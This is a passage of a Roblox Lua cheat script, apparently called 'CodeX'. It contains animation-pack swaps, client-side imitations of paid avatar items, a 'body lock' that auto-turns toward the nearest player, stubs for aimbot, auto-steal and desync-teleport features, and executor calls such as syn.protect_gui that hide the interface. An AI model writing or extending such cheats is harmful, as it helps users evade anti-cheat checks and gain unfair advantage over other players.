                elseif fallingStarsEnabled and backgroundStarsMode=="Grid" then
                    grid=buildGrid()
                end
            end
            if not fallingStarsEnabled or backgroundStarsMode=="None" then
                task.wait(.2)
            elseif backgroundStarsMode=="Default" then
                spawnDot(-.08,1.08,false,true);task.wait(.22)
            elseif backgroundStarsMode=="Stars" then
                spawnDot(1.08,-.08,false,true);task.wait(.15)
            elseif backgroundStarsMode=="Matrix" then
                spawnMatrix();task.wait(.05)
            elseif backgroundStarsMode=="Grid" then
                if not grid or not grid.Parent then grid=buildGrid() end
                gridOffset=(gridOffset+.002)%0.1
                for _,line in ipairs(grid:GetChildren()) do
                    if line.Name=="H" then line.Position=UDim2.fromScale(0,(line.Position.Y.Scale+gridOffset)%1)
                    else line.Position=UDim2.fromScale((line.Position.X.Scale+gridOffset)%1,0) end
                end
                task.wait(.03)
            elseif backgroundStarsMode=="Pulse" then
                spawnPulse();task.wait(1)
            elseif backgroundStarsMode=="Snow" then
                spawnDot(-.08,1.08,true,false);task.wait(.1)
            elseif backgroundStarsMode=="Circles" then
                spawnCircle();task.wait(.4)
            else
                task.wait(.2)
            end
        end
    end)
    return layer
end

local RembembiAnims = {
    WalkAnim  = 73718308412641,
    RunAnim   = 135515454877967,
    JumpAnim  = 78508480717326,
    FallAnim  = 78147885297412,
    SwimIdle  = 129183123083281,
    Swim      = 110657013921774,
    ClimbAnim = 129447497744818,
    Animation1 = 92849173543269,
    Animation2 = 132238900951109,
}

local startAnimToggle, stopAnimToggle

do
    local AnimRefs = { heartbeat=nil, savedAnimate=nil, originalAnims=nil }
    local LP_anim = Players.LocalPlayer
    local function isRembembiAnim(id)
        if not id then return false end
        for _,v in pairs(RembembiAnims) do if v == id then return true end end
        return false
    end
    local function saveOriginalAnims(char)
        local animate = char:FindFirstChild("Animate")
        if not animate then return end
        local function g(obj) return obj and obj.AnimationId or nil end
        local ids = {
            walk=g(animate.walk and animate.walk.WalkAnim),
            run=g(animate.run and animate.run.RunAnim),
            jump=g(animate.jump and animate.jump.JumpAnim),
            fall=g(animate.fall and animate.fall.FallAnim),
            climb=g(animate.climb and animate.climb.ClimbAnim),
            swim=g(animate.swim and animate.swim.Swim),
            swimidle=g(animate.swimidle and animate.swimidle.SwimIdle),
            idle1=g(animate.idle and animate.idle.Animation1),
            idle2=g(animate.idle and animate.idle.Animation2),
        }
        if not isRembembiAnim(ids.walk) then AnimRefs.originalAnims = ids end
    end
    local function applyRembembiAnims(char)
        local animate = char:FindFirstChild("Animate")
        if not animate then return end
        local function s(obj, id) if obj then obj.AnimationId = "rbxassetid://" .. id end end
        s(animate.walk and animate.walk.WalkAnim, RembembiAnims.WalkAnim)
        s(animate.run and animate.run.RunAnim, RembembiAnims.RunAnim)
        s(animate.jump and animate.jump.JumpAnim, RembembiAnims.JumpAnim)
        s(animate.fall and animate.fall.FallAnim, RembembiAnims.FallAnim)
        s(animate.climb and animate.climb.ClimbAnim, RembembiAnims.ClimbAnim)
        s(animate.swim and animate.swim.Swim, RembembiAnims.Swim)
        s(animate.swimidle and animate.swimidle.SwimIdle, RembembiAnims.SwimIdle)
        s(animate.idle and animate.idle.Animation1, RembembiAnims.Animation1)
        s(animate.idle and animate.idle.Animation2, RembembiAnims.Animation2)
    end
    local function restoreOriginalAnims(char)
        local orig = AnimRefs.originalAnims
        if not orig then return end
        local animate = char:FindFirstChild("Animate")
        if not animate then return end
        local function s(obj, id) if obj and id then obj.AnimationId = id end end
        s(animate.walk and animate.walk.WalkAnim, orig.walk)
        s(animate.run and animate.run.RunAnim, orig.run)
        s(animate.jump and animate.jump.JumpAnim, orig.jump)
        s(animate.fall and animate.fall.FallAnim, orig.fall)
        s(animate.climb and animate.climb.ClimbAnim, orig.climb)
        s(animate.swim and animate.swim.Swim, orig.swim)
        s(animate.swimidle and animate.swimidle.SwimIdle, orig.swimidle)
        s(animate.idle and animate.idle.Animation1, orig.idle1)
        s(animate.idle and animate.idle.Animation2, orig.idle2)
    end
    function startAnimToggle()
        if AnimRefs.heartbeat then AnimRefs.heartbeat:Disconnect(); AnimRefs.heartbeat = nil end
        local char = LP_anim.Character
        if char then saveOriginalAnims(char); applyRembembiAnims(char) end
        AnimRefs.heartbeat = RunService.Heartbeat:Connect(function()
            if not animEnabled then return end
            local c = LP_anim.Character
            if c then applyRembembiAnims(c) end
        end)
    end
    function stopAnimToggle()
        if AnimRefs.heartbeat then AnimRefs.heartbeat:Disconnect(); AnimRefs.heartbeat = nil end
        local char = LP_anim.Character
        if char then restoreOriginalAnims(char) end
    end
end

local cursedInstaReset
_GACC.extras={}
do
local ANIMATION_PACKS={
    ["Adidas Sports"]={WalkAnim=18537392113,RunAnim=18537384940,JumpAnim=18537380791,FallAnim=18537367238,SwimIdle=18537387180,Swim=18537389531,Animation1=18537376492,Animation2=18537371272,ClimbAnim=18537363391},
    ["Adidas Community"]={WalkAnim=122150855457006,RunAnim=82598234841035,JumpAnim=75290611992385,FallAnim=98600215928904,SwimIdle=109346520324160,Swim=133308483266208,Animation1=122257458498464,Animation2=102357151005774,ClimbAnim=88763136693023},
    ["Adidas Aura"]={WalkAnim=83842218823011,RunAnim=118320322718866,JumpAnim=109996626521204,FallAnim=95603166884636,SwimIdle=94922130551805,Swim=134530128383903,Animation1=110211186840347,Animation2=114191137265065,ClimbAnim=97824616490448},
    ["Wicked Popular"]={WalkAnim=92072849924640,RunAnim=72301599441680,JumpAnim=104325245285198,FallAnim=121152442762481,Animation1=118832222982049,ClimbAnim=131326830509784,SwimIdle=113199415118199,Swim=99384245425157,Animation2=76049494037641},
    Elder={WalkAnim=10921111375,RunAnim=10921104374,JumpAnim=10921107367,FallAnim=10921105765,SwimIdle=10921110146,Swim=10921108971,ClimbAnim=10921100400,Animation1=10921101664,Animation2=10921102574},
    Zombie={WalkAnim=10921355261,RunAnim=616163682,JumpAnim=10921351278,FallAnim=10921350320,SwimIdle=10921353442,Swim=10921352344,Animation1=10921344533,Animation2=10921345304,ClimbAnim=10921343576},
    Mage={WalkAnim=10921152678,RunAnim=10921148209,JumpAnim=10921149743,FallAnim=10921148939,SwimIdle=10921151661,Swim=10921150788,ClimbAnim=10921143404,Animation1=10921144709,Animation2=10921145797},
    ["Catwalk Glam"]={WalkAnim=109168724482748,RunAnim=81024476153754,JumpAnim=116936326516985,FallAnim=92294537340807,SwimIdle=98854111361360,Swim=134591743181628,ClimbAnim=119377220967554,Animation1=133806214992291,Animation2=94970088341563},
    Astronaut={WalkAnim=10921046031,RunAnim=10921039308,JumpAnim=10921042494,FallAnim=10921040576,SwimIdle=10921045006,Swim=10921044000,ClimbAnim=10921032124,Animation1=10921034824,Animation2=10921036806},
    ['Wicked "Dancing Through Life"']={WalkAnim=73718308412641,RunAnim=135515454877967,JumpAnim=78508480717326,FallAnim=78147885297412,SwimIdle=129183123083281,Swim=110657013921774,ClimbAnim=129447497744818,Animation1=92849173543269,Animation2=132238900951109},
    Werewolf={WalkAnim=10921342074,RunAnim=10921336997,FallAnim=10921337907,SwimIdle=10921341319,Swim=10921340419,ClimbAnim=10921329322,Animation1=10921330408,Animation2=10921333667},
    Superhero={WalkAnim=10921298616,RunAnim=10921291831,JumpAnim=10921294559,FallAnim=10921293373,SwimIdle=10921297391,Swim=10921295495,ClimbAnim=10921286911,Animation1=10921288909,Animation2=10921290167},
    Toy={WalkAnim=10921312010,RunAnim=10921306285,JumpAnim=10921308158,FallAnim=10921307241,SwimIdle=10921310341,Swim=10921309319,ClimbAnim=10921300839,Animation1=10921301576},
    ["No Boundaries"]={WalkAnim=18747074203,RunAnim=18747070484,JumpAnim=18747069148,FallAnim=18747062535,SwimIdle=18747071682,Swim=18747073181,ClimbAnim=18747060903,Animation1=18747067405,Animation2=18747063918},
    NFL={WalkAnim=110358958299415,RunAnim=117333533048078,JumpAnim=119846112151352,FallAnim=129773241321032,SwimIdle=79090109939093,Swim=132697394189921,ClimbAnim=134630013742019,Animation1=92080889861410,Animation2=74451233229259},
    ["Amazon Unboxed"]={WalkAnim=90478085024465,RunAnim=134824450619865,JumpAnim=121454505477205,FallAnim=94788218468396,SwimIdle=129126268464847,Swim=105962919001086,ClimbAnim=121145883950231,Animation1=98281136301627},
    Vampire={WalkAnim=10921326949,RunAnim=10921320299,JumpAnim=10921322186,FallAnim=10921321317,SwimIdle=10921325443,Swim=10921324408,ClimbAnim=10921314188,Animation1=10921315373},
    Knight={WalkAnim=657552124,RunAnim=657564596,JumpAnim=658409194,FallAnim=657600338,ClimbAnim=658360781,Animation1=657595757,Animation2=657595757},
    Pirate={WalkAnim=750785693,RunAnim=750783738,JumpAnim=750782230,FallAnim=750780242,ClimbAnim=750779899,Animation1=750781874,Animation2=750781874},
    Rthro={WalkAnim=2510202577,RunAnim=2510198475,JumpAnim=2510197830,FallAnim=2510195892,ClimbAnim=2510192778,Animation1=2510196951,Animation2=2510196951},
    Ninja={Run=656118852,Walk=656121766,Jump=656117878,Fall=656115606,Swim=656119721,SwimIdle=656121397,Climb=656114359,Idle={656117400,656118341,886742569}},
    Robot={Run=616091570,Walk=616095330,Jump=616090535,Fall=616087089,Swim=616092998,SwimIdle=616094091,Climb=616086039,Idle={616088211,616089559,885531463}},
    Levitation={Run=616010382,Walk=616013216,Jump=616008936,Fall=616005863,Swim=616011509,SwimIdle=616012453,Climb=616003713,Idle={616006778,616008087,886862142}},
    Stylish={Run=616140816,Walk=616146177,Jump=616139451,Fall=616134815,Swim=616143378,SwimIdle=616144772,Climb=616133594,Idle={616136790,616138447,886888594}},
    Bubbly={Run=910025107,Walk=910034870,Jump=910016857,Fall=910001910,Swim=910028158,SwimIdle=910030921,Climb=909997997,Idle={910004836,910009958,1018536639}},
    Cartoon={Run=742638842,Walk=742640026,Jump=742637942,Fall=742637151,Swim=742639220,SwimIdle=742639812,Climb=742636889,Idle={742637544,742638445,885477856}},
}
local selectedAnimPack="Adidas Sports"
local headlessEnabled=false
local korbloxEnabled=false
local bodyLockEnabled=false
local bodyLockRadius=60
local bodyLockConn=nil
local autoResetOnDeath=false
local deathResetConn=nil
local deathResetCharConn=nil
local HEADLESS_MESH_ID="rbxassetid://1095708"
local KORBLOX_MESH_ID="rbxassetid://101851696"
local KORBLOX_TEXTURE_ID="rbxassetid://101851254"
local cosmeticState=setmetatable({},{__mode="k"})

local function animPick(pack,...)
    for i=1,select("#",...) do local v=pack[select(i,...)]; if v~=nil then return v end end
end
local function ensureAnimation(folder,name)
    if not folder then return nil end
    local obj=folder:FindFirstChild(name)
    if not obj then obj=Instance.new("Animation"); obj.Name=name; obj.Parent=folder end
    return obj
end
local applyingAnimPack=false
local function applyAnimationPack(packName,char)
    if applyingAnimPack then return false end
    local pack=ANIMATION_PACKS[packName]; if not pack then return false end
    applyingAnimPack=true
    char=char or LP.Character
    if not char then applyingAnimPack=false; return false end
    local animate,animateReady
    for _=1,40 do
        animate=char:FindFirstChild("Animate")
        if animate and animate:FindFirstChild("idle") and animate:FindFirstChild("run") and animate:FindFirstChild("walk") then animateReady=true; break end
        task.wait(.1)
    end
    if not animateReady then applyingAnimPack=false; return false end
    local hum=char:FindFirstChildOfClass("Humanoid")
    if hum then for _,track in ipairs(hum:GetPlayingAnimationTracks()) do pcall(function() track:Stop(0) end) end end
    local function set(folder,objName,id) local obj=ensureAnimation(animate:FindFirstChild(folder),objName); if obj and id then obj.AnimationId="rbxassetid://"..tostring(id) end end
    set("walk","WalkAnim",animPick(pack,"WalkAnim","Walk")); set("run","RunAnim",animPick(pack,"RunAnim","Run"))
    set("jump","JumpAnim",animPick(pack,"JumpAnim","Jump")); set("fall","FallAnim",animPick(pack,"FallAnim","Fall"))
    set("climb","ClimbAnim",animPick(pack,"ClimbAnim","Climb")); set("swim","Swim",animPick(pack,"Swim"))
    set("swimidle","SwimIdle",animPick(pack,"SwimIdle") or animPick(pack,"Swim"))
    local idle=animate:FindFirstChild("idle")
    if idle then
        local ids=pack.Idle or {animPick(pack,"Animation1"),animPick(pack,"Animation2")}
        if ids[1] or ids[2] then
            local id1=ids[1] or ids[2]; local id2=ids[2] or ids[1]
            local a1=ensureAnimation(idle,"Animation1"); local a2=ensureAnimation(idle,"Animation2")
            if a1 then a1.AnimationId="rbxassetid://"..tostring(id1) end
            if a2 then a2.AnimationId="rbxassetid://"..tostring(id2) end
            for i=3,#ids do local a=ensureAnimation(idle,"Animation"..i); if a then a.AnimationId="rbxassetid://"..tostring(ids[i]) end end
        end
    end
    animate.Disabled=true; task.wait(.06); animate.Disabled=false
    if hum then pcall(function() hum:ChangeState(Enum.HumanoidStateType.Landed); task.wait(.03); hum:ChangeState(Enum.HumanoidStateType.Running) end) end
    selectedAnimPack=packName; applyingAnimPack=false; return true
end

local function applyHeadless(char,enabled)
    local head=char and char:FindFirstChild("Head"); if not head then return end
    local state=cosmeticState[char] or {}; cosmeticState[char]=state
    if enabled then
        if state.headTransparency==nil then state.headTransparency=head.Transparency; state.headCanCollide=head.CanCollide; local face=head:FindFirstChild("face"); state.face=face and face:Clone() or nil end
        head.Transparency=1; head.CanCollide=false
        local face=head:FindFirstChild("face"); if face then face:Destroy() end
        local old=head:FindFirstChild("CodeXCCHeadlessMesh"); if old then old:Destroy() end
        local mesh=Instance.new("SpecialMesh",head); mesh.Name="CodeXCCHeadlessMesh"; mesh.MeshType=Enum.MeshType.FileMesh; mesh.MeshId=HEADLESS_MESH_ID; mesh.Scale=Vector3.new(.001,.001,.001)
    else
        local mesh=head:FindFirstChild("CodeXCCHeadlessMesh"); if mesh then mesh:Destroy() end
        if state.headTransparency~=nil then
            head.Transparency=state.headTransparency; head.CanCollide=state.headCanCollide
            if state.face and not head:FindFirstChild("face") then state.face:Clone().Parent=head end
            state.headTransparency=nil; state.headCanCollide=nil; state.face=nil
        end
    end
end

local function applyKorblox(char,enabled)
    local hum=char and char:FindFirstChildOfClass("Humanoid"); if not hum then return end
    local state=cosmeticState[char] or {}; cosmeticState[char]=state
    if hum.RigType==Enum.HumanoidRigType.R6 then
        local leg=char:FindFirstChild("Right Leg"); if not leg then return end
        if enabled then
            if not state.r6LegColor then state.r6LegColor=leg.Color; state.r6Meshes={}; for _,v in ipairs(leg:GetChildren()) do if v:IsA("SpecialMesh") or v:IsA("CharacterMesh") then table.insert(state.r6Meshes,v:Clone()); v:Destroy() end end end
            leg.Color=Color3.fromRGB(64,64,64); local old=leg:FindFirstChild("CodeXCCKorbloxMesh"); if old then old:Destroy() end
            local mesh=Instance.new("SpecialMesh",leg); mesh.Name="CodeXCCKorbloxMesh"; mesh.MeshType=Enum.MeshType.FileMesh; mesh.MeshId=KORBLOX_MESH_ID; mesh.TextureId=KORBLOX_TEXTURE_ID
        else
            local mesh=leg:FindFirstChild("CodeXCCKorbloxMesh"); if mesh then mesh:Destroy() end
            if state.r6LegColor then leg.Color=state.r6LegColor end
            if state.r6Meshes then for _,v in ipairs(state.r6Meshes) do v:Clone().Parent=leg end end
            state.r6LegColor=nil; state.r6Meshes=nil
        end
    else
        local upper=char:FindFirstChild("RightUpperLeg"); local lower=char:FindFirstChild("RightLowerLeg"); local foot=char:FindFirstChild("RightFoot")
        if not upper then return end
        if enabled then
            if not state.r15Transparency then state.r15Transparency={upper.Transparency,lower and lower.Transparency or 0,foot and foot.Transparency or 0} end
            upper.Transparency=1; if lower then lower.Transparency=1 end; if foot then foot.Transparency=1 end
            local old=char:FindFirstChild("CodeXCCKorbloxLeg"); if old then old:Destroy() end
            local leg=Instance.new("Part",char); leg.Name="CodeXCCKorbloxLeg"; leg.Size=Vector3.new(1,2,1); leg.Anchored=false; leg.CanCollide=false; leg.Massless=true; leg.Color=Color3.fromRGB(64,64,64)
            local mesh=Instance.new("SpecialMesh",leg); mesh.MeshType=Enum.MeshType.FileMesh; mesh.MeshId=KORBLOX_MESH_ID; mesh.TextureId=KORBLOX_TEXTURE_ID
            local weld=Instance.new("Weld",leg); weld.Name="CodeXCCKorbloxWeld"; weld.Part0=upper; weld.Part1=leg; weld.C0=CFrame.new(0,-.8,0)
        else
            local vals=state.r15Transparency
            if vals then upper.Transparency=vals[1]; if lower then lower.Transparency=vals[2] end; if foot then foot.Transparency=vals[3] end end
            local leg=char:FindFirstChild("CodeXCCKorbloxLeg"); if leg then leg:Destroy() end; state.r15Transparency=nil
        end
    end
end

local function nearestBodyLockTarget()
    local char=LP.Character; local root=char and char:FindFirstChild("HumanoidRootPart"); if not root then return nil end
    local nearest,shortest=nil,math.huge
    for _,plr in ipairs(Players:GetPlayers()) do
        if plr~=LP and plr.Character then local tr=plr.Character:FindFirstChild("HumanoidRootPart"); local hum=plr.Character:FindFirstChildOfClass("Humanoid")
            if tr and hum and hum.Health>0 then local dist=(tr.Position-root.Position).Magnitude; if dist<=bodyLockRadius and dist<shortest then shortest=dist; nearest=plr end end
        end
    end
    return nearest
end
local function stopBodyLock()
    bodyLockEnabled=false; if bodyLockConn then bodyLockConn:Disconnect(); bodyLockConn=nil end
    local hum=LP.Character and LP.Character:FindFirstChildOfClass("Humanoid"); if hum then hum.AutoRotate=true end
end
local function startBodyLock()
    if bodyLockConn then return end; bodyLockEnabled=true
    bodyLockConn=RunService.Heartbeat:Connect(function()
        if not bodyLockEnabled then return end
        local char=LP.Character; local root=char and char:FindFirstChild("HumanoidRootPart"); local hum=char and char:FindFirstChildOfClass("Humanoid")
        if not root or not hum or hum.Health<=0 then return end
        local target=nearestBodyLockTarget(); local tr=target and target.Character and target.Character:FindFirstChild("HumanoidRootPart")
        if tr then local offset=Vector3.new(tr.Position.X,root.Position.Y,tr.Position.Z)-root.Position
            if offset.Magnitude>.1 then hum.AutoRotate=false; local cross=root.CFrame.LookVector:Cross(offset.Unit); local av=root.AssemblyAngularVelocity; root.AssemblyAngularVelocity=Vector3.new(av.X,cross.Y*40,av.Z) end
        else hum.AutoRotate=true end
    end)
end

local function setupAutoResetOnDeath()
    if deathResetConn then deathResetConn:Disconnect(); deathResetConn=nil end
    if autoResetOnDeath then
        local hum=LP.Character and LP.Character:FindFirstChildOfClass("Humanoid")
        if hum then deathResetConn=hum.Died:Connect(function() if autoResetOnDeath and cursedInstaReset then cursedInstaReset() end end) end
        if not deathResetCharConn then deathResetCharConn=LP.CharacterAdded:Connect(function() task.wait(.5); setupAutoResetOnDeath() end) end
    elseif deathResetCharConn then deathResetCharConn:Disconnect(); deathResetCharConn=nil end
end

_GACC.extras.packs=ANIMATION_PACKS
_GACC.extras.getPack=function() return selectedAnimPack end
_GACC.extras.setPack=function(name,applyNow,char)
    if ANIMATION_PACKS[name] then selectedAnimPack=name; if applyNow then return applyAnimationPack(name,char) end; return true end
    return false
end
_GACC.extras.applyPack=applyAnimationPack
_GACC.extras.getHeadless=function() return headlessEnabled end
_GACC.extras.setHeadless=function(on,char) headlessEnabled=on==true; if char then applyHeadless(char,headlessEnabled) end end
_GACC.extras.getKorblox=function() return korbloxEnabled end
_GACC.extras.setKorblox=function(on,char) korbloxEnabled=on==true; if char then applyKorblox(char,korbloxEnabled) end end
_GACC.extras.getBodyLock=function() return bodyLockEnabled end
_GACC.extras.setBodyLockState=function(on) bodyLockEnabled=on==true end
_GACC.extras.startBodyLock=startBodyLock
_GACC.extras.stopBodyLock=stopBodyLock
_GACC.extras.getBodyLockRadius=function() return bodyLockRadius end
_GACC.extras.setBodyLockRadius=function(v) bodyLockRadius=math.clamp(tonumber(v) or 60,5,200); return bodyLockRadius end
_GACC.extras.getAutoReset=function() return autoResetOnDeath end
_GACC.extras.setAutoResetState=function(on) autoResetOnDeath=on==true end
_GACC.extras.setupAutoReset=setupAutoResetOnDeath
_GACC.extras.onCharacter=function(char)
    applyHeadless(char,headlessEnabled); applyKorblox(char,korbloxEnabled)
    if selectedAnimPack and ANIMATION_PACKS[selectedAnimPack] then task.spawn(function() task.wait(.2); applyAnimationPack(selectedAnimPack,char) end) end
end
_GACC.extras.reset=function(char)
    selectedAnimPack="Adidas Sports"; headlessEnabled=false; korbloxEnabled=false; autoResetOnDeath=false; bodyLockRadius=60
    stopBodyLock(); setupAutoResetOnDeath()
    if char then applyHeadless(char,false); applyKorblox(char,false) end
    task.spawn(function() applyAnimationPack(selectedAnimPack) end)
end
end

refreshSpeedModeLabel,saveConfig,getCodeXDisplayedSpeed=nil,nil,nil
startUnwalk,stopUnwalk,setupMedusa,stopMedusaCounter=nil,nil,nil,nil
startAntiRagdoll,stopAntiRagdoll,startAutoLeft,stopAutoLeft,startAutoRight,stopAutoRight=nil,nil,nil,nil,nil,nil
startAntiDie,stopAntiDie,startAntiFling,stopAntiFling=nil,nil,nil,nil
startAutoTP,stopAutoTP,enableAntiLag,disableAntiLag,enableStretchRez,disableStretchRez=nil,nil,nil,nil,nil,nil
startBatAimbot,stopBatAimbot,queueAutoBatStart,runDrop,runTPFloor=nil,nil,nil,nil,nil
startAimbotV2,stopAimbotV2,startMirrorTpDown,stopMirrorTpDown=nil,nil,nil,nil
startBatDesyncTp,stopBatDesyncTp=nil,nil
startAutoSteal,stopAutoSteal,toggleCarryMode,toggleLaggerMode=nil,nil,nil,nil

-- ============================================================
-- CARRY MODE
-- Kept near the main state declarations so it is easy to find.
-- ============================================================
toggleCarryMode=function()
    -- Carry is a shared submode.  The same bind switches Normal/Carry inside
    -- either the standard speed family or the lagger speed family.
    if laggerModeEnabled or laggerCarryActive then
        laggerCarryActive=not laggerCarryActive
        laggerModeEnabled=not laggerCarryActive
        carrySpeedActive=false
        _GACC.manualCarryMode=false
    else
        carrySpeedActive=not carrySpeedActive
        _GACC.manualCarryMode=carrySpeedActive
    end
    refreshSpeedModeLabel()
    if mobBtnRefs.carrySpeed then mobBtnRefs.carrySpeed(carrySpeedActive or laggerCarryActive) end
    if mobBtnRefs.lagger then mobBtnRefs.lagger(laggerModeEnabled) end
    if mobBtnRefs.laggerCarry then mobBtnRefs.laggerCarry(laggerCarryActive) end
    if _GACC.safeCarryVisual then _GACC.safeCarryVisual(carrySpeedActive) end
    if _GACC.safeLaggerVisual then _GACC.safeLaggerVisual(laggerModeEnabled) end
    if _GACC.safeLaggerCarryVisual then _GACC.safeLaggerCarryVisual(laggerCarryActive) end
end

toggleLaggerCarryMode=function()
    laggerCarryActive=not laggerCarryActive
    if laggerCarryActive then
        _GACC.manualCarryMode=false
        laggerModeEnabled=false
        carrySpeedActive=false
    end
    refreshSpeedModeLabel()
    if mobBtnRefs.carrySpeed then mobBtnRefs.carrySpeed(carrySpeedActive or laggerCarryActive) end
    if mobBtnRefs.lagger then mobBtnRefs.lagger(laggerModeEnabled) end
    if mobBtnRefs.laggerCarry then mobBtnRefs.laggerCarry(laggerCarryActive) end
    if _GACC.safeCarryVisual then _GACC.safeCarryVisual(carrySpeedActive) end
    if _GACC.safeLaggerVisual then _GACC.safeLaggerVisual(laggerModeEnabled) end
    if _GACC.safeLaggerCarryVisual then _GACC.safeLaggerCarryVisual(laggerCarryActive) end
end


local findBat = function()
    local c = LP.Character; if not c then return nil end
    local bp = LP:FindFirstChildOfClass("Backpack")
    for _,ch in ipairs(c:GetChildren()) do
        if ch:IsA("Tool") and ch.Name:lower():find("bat") then return ch end
    end
    if bp then
        for _,ch in ipairs(bp:GetChildren()) do
            if ch:IsA("Tool") and ch.Name:lower():find("bat") then return ch end
        end
    end
    return nil
end


local isNearPodiumWithPrompt

local function addShimmerToLabel(lbl,color1,color2)
    local gr=Instance.new("UIGradient",lbl)
    gr.Color=ColorSequence.new({
        ColorSequenceKeypoint.new(0,  color1 or Color3.fromRGB(150,150,150)),
        ColorSequenceKeypoint.new(0.3,Color3.fromRGB(230,230,230)),
        ColorSequenceKeypoint.new(0.6,color2 or Color3.fromRGB(255,255,255)),
        ColorSequenceKeypoint.new(1,  color1 or Color3.fromRGB(150,150,150))
    })
    gr.Transparency=NumberSequence.new({NumberSequenceKeypoint.new(0,0.3,0),NumberSequenceKeypoint.new(0.5,0,0),NumberSequenceKeypoint.new(1,0.3,0)})
    return gr
end

local fovConn=nil
local function applyFOV()
    if fovConn then fovConn:Disconnect() end
    fovConn=RunService.RenderStepped:Connect(function() local cam=workspace.CurrentCamera;if cam then cam.FieldOfView=fovValue end end)
end
applyFOV()


function createPingNotificationLegacy()
    if pingNotification then
        pcall(function() pingNotification:Destroy() end)
        pingNotification = nil
    end
    local sg=Instance.new("ScreenGui")
    sg.Name="PingNotification"; sg.ResetOnSpawn=false; sg.IgnoreGuiInset=true; sg.DisplayOrder=999
    pcall(function() if syn and syn.protect_gui then syn.protect_gui(sg) end end)
    if not pcall(function() sg.Parent=game:GetService("CoreGui") end) then
        sg.Parent=LP:WaitForChild("PlayerGui")
    end
    local shadow=Instance.new("Frame",sg); shadow.Size=UDim2.fromOffset(316,92); shadow.Position=UDim2.new(1,28,0,29)
    shadow.BackgroundColor3=Color3.fromRGB(0,0,0); shadow.BackgroundTransparency=.52; shadow.BorderSizePixel=0; shadow.ZIndex=8; Instance.new("UICorner",shadow).CornerRadius=UDim.new(0,16)
    local card=Instance.new("CanvasGroup",sg); card.Size=UDim2.fromOffset(316,92); card.Position=UDim2.new(1,24,0,22)
    card.BackgroundColor3=Color3.fromRGB(10,10,15); card.BackgroundTransparency=.04; card.BorderSizePixel=0; card.ZIndex=10; card.ClipsDescendants=true; card.GroupTransparency=.08
    Instance.new("UICorner",card).CornerRadius=UDim.new(0,16)
    local cStroke=Instance.new("UIStroke",card); cStroke.Color=Color3.fromRGB(255,112,90); cStroke.Thickness=1; cStroke.Transparency=.38
    local cardGrad=Instance.new("UIGradient",card); cardGrad.Color=ColorSequence.new({ColorSequenceKeypoint.new(0,Color3.fromRGB(24,17,22)),ColorSequenceKeypoint.new(.55,Color3.fromRGB(11,11,17)),ColorSequenceKeypoint.new(1,Color3.fromRGB(16,13,20))}); cardGrad.Rotation=12
    local rail=Instance.new("Frame",card); rail.Size=UDim2.new(0,4,1,-18); rail.Position=UDim2.fromOffset(0,9); rail.BackgroundColor3=Color3.fromRGB(255,96,78); rail.BorderSizePixel=0; rail.ZIndex=12; Instance.new("UICorner",rail).CornerRadius=UDim.new(1,0)
    local badge=Instance.new("Frame",card); badge.Size=UDim2.fromOffset(58,58); badge.Position=UDim2.fromOffset(15,17); badge.BackgroundColor3=Color3.fromRGB(8,10,22); badge.BorderSizePixel=0; badge.ZIndex=12; Instance.new("UICorner",badge).CornerRadius=UDim.new(1,0)
    local badgeDepth=Instance.new("UIStroke",badge); badgeDepth.Color=_GACC.accent; badgeDepth.Thickness=2; badgeDepth.Transparency=.08
    local badgeGrad=Instance.new("UIGradient",badge); badgeGrad.Color=ColorSequence.new(Color3.fromRGB(34,38,70),Color3.fromRGB(5,7,16)); badgeGrad.Rotation=45
    local codeXBadge=Instance.new("TextLabel",badge); codeXBadge.Size=UDim2.fromScale(1,1); codeXBadge.BackgroundTransparency=1; codeXBadge.Text=""; codeXBadge.TextColor3=_GACC.accent; codeXBadge.TextStrokeColor3=Color3.fromRGB(0,0,0); codeXBadge.TextStrokeTransparency=.25; codeXBadge.Font=Enum.Font.GothamBlack; codeXBadge.TextSize=38; codeXBadge.ZIndex=13
    local badgeSub=Instance.new("TextLabel",badge); badgeSub.AnchorPoint=Vector2.new(.5,.5); badgeSub.Position=UDim2.fromScale(.5,.72); badgeSub.Size=UDim2.fromOffset(25,12); badgeSub.BackgroundTransparency=1; badgeSub.Text="CodeX"; badgeSub.TextColor3=Color3.fromRGB(245,247,255); badgeSub.Font=Enum.Font.GothamBlack; badgeSub.TextSize=8; badgeSub.ZIndex=14
    local warnLbl=Instance.new("TextLabel",card); warnLbl.Size=UDim2.fromOffset(112,18); warnLbl.Position=UDim2.fromOffset(87,11); warnLbl.BackgroundTransparency=1; warnLbl.Text="HIGH PING"; warnLbl.TextColor3=Color3.fromRGB(255,238,233); warnLbl.Font=Enum.Font.GothamBlack; warnLbl.TextSize=13; warnLbl.TextXAlignment=Enum.TextXAlignment.Left; warnLbl.ZIndex=12
    local pingLbl=Instance.new("TextLabel",card); pingLbl.Size=UDim2.fromOffset(125,35); pingLbl.Position=UDim2.fromOffset(85,28); pingLbl.BackgroundTransparency=1; pingLbl.Text="-- ms"; pingLbl.TextColor3=Color3.fromRGB(255,112,90); pingLbl.Font=Enum.Font.GothamBlack; pingLbl.TextSize=24; pingLbl.TextXAlignment=Enum.TextXAlignment.Left; pingLbl.ZIndex=12
    local duelPill=Instance.new("Frame",card); duelPill.Size=UDim2.fromOffset(104,24); duelPill.Position=UDim2.fromOffset(85,61); duelPill.BackgroundColor3=Color3.fromRGB(57,39,21); duelPill.BackgroundTransparency=.12; duelPill.BorderSizePixel=0; duelPill.ZIndex=12; Instance.new("UICorner",duelPill).CornerRadius=UDim.new(1,0)
    local duelStroke=Instance.new("UIStroke",duelPill); duelStroke.Color=Color3.fromRGB(255,183,77); duelStroke.Transparency=.45; duelStroke.Thickness=1
    local duelDot=Instance.new("Frame",duelPill); duelDot.AnchorPoint=Vector2.new(.5,.5); duelDot.Position=UDim2.new(0,12,.5,0); duelDot.Size=UDim2.fromOffset(6,6); duelDot.BackgroundColor3=Color3.fromRGB(255,183,77); duelDot.BorderSizePixel=0; duelDot.ZIndex=13; Instance.new("UICorner",duelDot).CornerRadius=UDim.new(1,0)
    local duelLbl=Instance.new("TextLabel",duelPill); duelLbl.Size=UDim2.new(1,-24,1,0); duelLbl.Position=UDim2.fromOffset(22,0); duelLbl.BackgroundTransparency=1; duelLbl.Text="AVOID DUELS"; duelLbl.TextColor3=Color3.fromRGB(255,207,130); duelLbl.Font=Enum.Font.GothamBlack; duelLbl.TextSize=9; duelLbl.TextXAlignment=Enum.TextXAlignment.Left; duelLbl.ZIndex=13
